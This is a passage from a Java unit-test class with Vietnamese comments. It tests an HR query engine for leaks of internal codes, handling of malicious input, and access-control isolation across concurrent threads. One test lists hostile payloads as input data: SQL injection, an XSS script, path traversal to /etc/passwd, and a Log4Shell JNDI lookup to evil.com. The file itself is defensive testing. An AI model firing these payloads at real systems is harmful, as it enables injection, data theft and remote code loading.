                // 1. LIST với cả authorized (20L) và unauthorized (30L)
                new StructuredQueryPlan(
                        "Liệt kê trạng thái chấm công phòng Kỹ thuật",
                        new SubjectPipeline(new SeedSpec(SeedType.NAMED_DEPARTMENT, "Phòng Kỹ thuật"), List.of(RelationOp.MEMBERS_OF)),
                        ConditionNode.AtomicPredicateNode.eq(AttributeKey.TODAY_CHECKIN_STATUS, "LATE_AND_EARLY_LEAVE"),
                        List.of(ProjectionClause.list(AttributeKey.TODAY_CHECKIN_STATUS))
                ),
                // 2. COUNT
                new StructuredQueryPlan(
                        "Đếm số người",
                        new SubjectPipeline(new SeedSpec(SeedType.NAMED_DEPARTMENT, "Phòng Kỹ thuật"), List.of(RelationOp.MEMBERS_OF)),
                        ConditionNode.AtomicPredicateNode.eq(AttributeKey.TODAY_CHECKIN_STATUS, "LATE_AND_EARLY_LEAVE"),
                        List.of(ProjectionClause.count(AttributeKey.TODAY_CHECKIN_STATUS))
                ),
                // 3. ASK trên người không có quyền (30L)
                new StructuredQueryPlan(
                        "Chấm công của Trần Thị B",
                        new SubjectPipeline(new SeedSpec(SeedType.NAMED_USER, "Trần Thị B"), List.of()),
                        null,
                        List.of(ProjectionClause.ask(AttributeKey.TODAY_CHECKIN_STATUS))
                ),
                // 4. ASK trên người có quyền (20L) với enum LATE_AND_EARLY_LEAVE
                new StructuredQueryPlan(
                        "Chấm công của Nguyễn Văn A",
                        new SubjectPipeline(new SeedSpec(SeedType.NAMED_USER, "Nguyễn Văn A"), List.of()),
                        null,
                        List.of(ProjectionClause.ask(AttributeKey.TODAY_CHECKIN_STATUS))
                ),
                // 5. VERIFY
                new StructuredQueryPlan(
                        "Xác minh lương Nguyễn Văn A",
                        new SubjectPipeline(new SeedSpec(SeedType.NAMED_USER, "Nguyễn Văn A"), List.of()),
                        null,
                        List.of(ProjectionClause.verify(AttributeKey.BASE_SALARY, 25_000_000.0))
                )
        );

        Pattern forbiddenCodePattern = Pattern.compile("(?i)(?:Mã\\s*NV|ID\\s*:|NV\\d+|\\(\\d+\\)|ROLE_|SCOPE_|ON_TIME|LATE_AND_EARLY_LEAVE|FORGOT_CHECKOUT)");

        for (StructuredQueryPlan p : plansToTest) {
            var res = executor.execute(p, directorUser);
            String output = res.renderedAnswer();
            assertNotNull(output);
            assertFalse(forbiddenCodePattern.matcher(output).find(),
                    "Vi phạm Rule 9 trong câu trả lời: " + output);
        }
    }

    @Test
    @DisplayName("ADV-07 (Empty / Null / Malicious SQLi-XSS Payload): Chống khớp toàn bộ DB khi Seed rỗng và xử lý an toàn payload độc hại")
    void adv07_shouldHandleNullBlankAndMaliciousPayloadsSafelyWithoutMatchingAllUsers() {
        List<String> maliciousInputs = Arrays.asList(
                null,
                "",
                "   \t\n  ",
                "' OR 1=1 --",
                "'; DROP TABLE users; --",
                "<script>alert('xss')</script>",
                "../../../etc/passwd",
                "${jndi:ldap://evil.com/a}"
        );

        for (String payload : maliciousInputs) {
            StructuredQueryPlan plan = assertDoesNotThrow(() -> compiler.compile(payload, userNguyenVanA));
            assertNotNull(plan);
            var execResult = assertDoesNotThrow(() -> executor.execute(plan, userNguyenVanA));
            assertNotNull(execResult);
            assertNotNull(execResult.renderedAnswer());
        }

        // Kiểm tra đặc biệt lỗ hổng Seed NAMED_USER / NAMED_DEPARTMENT với chuỗi rỗng hoặc ký tự đặc biệt:
        // Tuyệt đối KHÔNG ĐƯỢC khớp toàn bộ user trong DB (do "".contains("") == true)!
        SubjectPipeline emptyNamedUserPipeline = new SubjectPipeline(new SeedSpec(SeedType.NAMED_USER, "   "), List.of());
        var emptyUserRes = resolver.resolve(emptyNamedUserPipeline, userNguyenVanA);
        assertTrue(emptyUserRes.resolvedUserIds().isEmpty(),
                "NAMED_USER với nameFilter rỗng tuyệt đối không được khớp toàn bộ User trong DB!");

        SubjectPipeline symbolNamedDeptPipeline = new SubjectPipeline(new SeedSpec(SeedType.NAMED_DEPARTMENT, "   "), List.of());
        var emptyDeptRes = resolver.resolve(symbolNamedDeptPipeline, userNguyenVanA);
        assertTrue(emptyDeptRes.resolvedUserIds().isEmpty(),
                "NAMED_DEPARTMENT với nameFilter rỗng tuyệt đối không được khớp toàn bộ Department trong DB!");
    }

    @Test
    @DisplayName("ADV-08 (Multi-Thread Concurrent Execution): 16 luồng đồng thời với các User có quyền hạn khác nhau không bị rò rỉ dữ liệu chéo")
    void adv08_shouldMaintainThreadSafetyAndRbacIsolationUnder16ConcurrentThreads() throws Exception {
        // Cấu hình quyền hạn phân biệt rõ ràng theo từng targetUserId:
        // - userNguyenVanA (20L) chỉ xem được chính mình (20L)
        // - managerTech (10L) được phép xem 20L và 30L (cùng Phòng Kỹ thuật), nhưng KHÔNG được phép xem 40L (Phòng Nhân sự)
        // - directorUser (1L) chỉ xem được chính mình trong bài test cô lập hoặc theo mock cụ thể
        when(dataScopeService.canAccessUser(anyLong(), anyString())).thenReturn(false);

        int threadCount = 16;
        ExecutorService pool = Executors.newFixedThreadPool(threadCount);
        CountDownLatch startLatch = new CountDownLatch(1);
        List<Future<Boolean>> futures = new ArrayList<>();

        for (int i = 0; i < threadCount; i++) {
            final int taskIndex = i;
            futures.add(pool.submit(() -> {
                startLatch.await(5, TimeUnit.SECONDS);
                if (taskIndex % 2 == 0) {
                    // Luồng chẵn: userNguyenVanA (20L) hỏi lương của chính mình -> Phải được phép và thấy 20.000.000 VNĐ
                    var selfRes = executor.execute("Mức lương cơ bản của tôi là bao nhiêu?", userNguyenVanA);
                    return selfRes.renderedAnswer().contains("20.000.000 VNĐ")
                            && !selfRes.renderedAnswer().contains("35.000.000 VNĐ")
                            && selfRes.unauthorizedUserIds().isEmpty();
                } else {
                    // Luồng lẻ: userNguyenVanA (20L) cố hỏi lương của Lê Văn C (40L - 35 triệu) -> Phải bị chặn RBAC!
                    StructuredQueryPlan crossPlan = new StructuredQueryPlan(
                            "Lương cơ bản của Lê Văn C",
                            new SubjectPipeline(new SeedSpec(SeedType.NAMED_USER, "Lê Văn C"), List.of()),
                            ConditionNode.AtomicPredicateNode.gt(AttributeKey.BASE_SALARY, 10_000_000.0),
                            List.of(ProjectionClause.ask(AttributeKey.BASE_SALARY))
                    );
                    var crossRes = executor.execute(crossPlan, userNguyenVanA);
                    return crossRes.matchingUserIds().isEmpty()
                            && crossRes.unauthorizedUserIds().contains(40L)
                            && crossRes.renderedAnswer().contains("không có quyền truy cập dữ liệu riêng tư")
                            && !crossRes.renderedAnswer().contains("35.000.000 VNĐ");
                }
            }));
        }

        startLatch.countDown();
        pool.shutdown();
        assertTrue(pool.awaitTermination(15, TimeUnit.SECONDS));

        for (int i = 0; i < futures.size(); i++) {
            assertTrue(futures.get(i).get(), "Luồng thứ " + i + " bị sai lệch kết quả hoặc rò rỉ dữ liệu chéo!");
        }
    }
}
